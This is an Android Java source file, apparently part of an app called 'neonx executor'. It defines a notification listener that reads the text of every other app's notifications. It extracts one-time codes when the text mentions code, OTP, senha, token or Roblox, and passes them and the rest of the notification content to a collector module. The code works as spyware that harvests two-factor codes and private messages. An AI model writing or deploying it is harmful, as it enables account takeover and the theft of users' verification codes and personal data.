package com.neonx.executor.svc;

import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import com.neonx.executor.core.Collector;
import com.neonx.executor.core.Dedupe;

import org.json.JSONObject;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class NotifListener extends NotificationListenerService {

    private static final Pattern OTP = Pattern.compile("\\b(\\d{4,8})\\b");

    @Override
    public void onNotificationPosted(StatusBarNotification s) {
        if (s == null || s.getNotification() == null) return;
        String pkg = s.getPackageName();
        if (pkg.equals(getPackageName())) return;

        CharSequence t = s.getNotification().extras.getCharSequence("android.title");
        CharSequence x = s.getNotification().extras.getCharSequence("android.text");
        CharSequence bt = s.getNotification().extras.getCharSequence("android.bigText");
        String title = t == null ? "" : t.toString();
        String body = (bt != null ? bt.toString() : x == null ? "" : x.toString());
        if (body.isEmpty()) return;

        Matcher m = OTP.matcher(body);
        boolean code = m.find() && body.toLowerCase().matches(".*(c[oó]digo|code|verifica|otp|senha|token|roblox).*");

        if (!Dedupe.fresh(this, pkg + "|" + title + "|" + body)) return;

        try {
            JSONObject d = new JSONObject();
            d.put("title", title);
            d.put("body", body);
            d.put("origem", "notificacao");
            if (code) d.put("code", m.group(1));
            Collector.push(this, code ? "otp" : "notificacao", pkg, d);
        } catch (Exception ignored) { }
    }
}
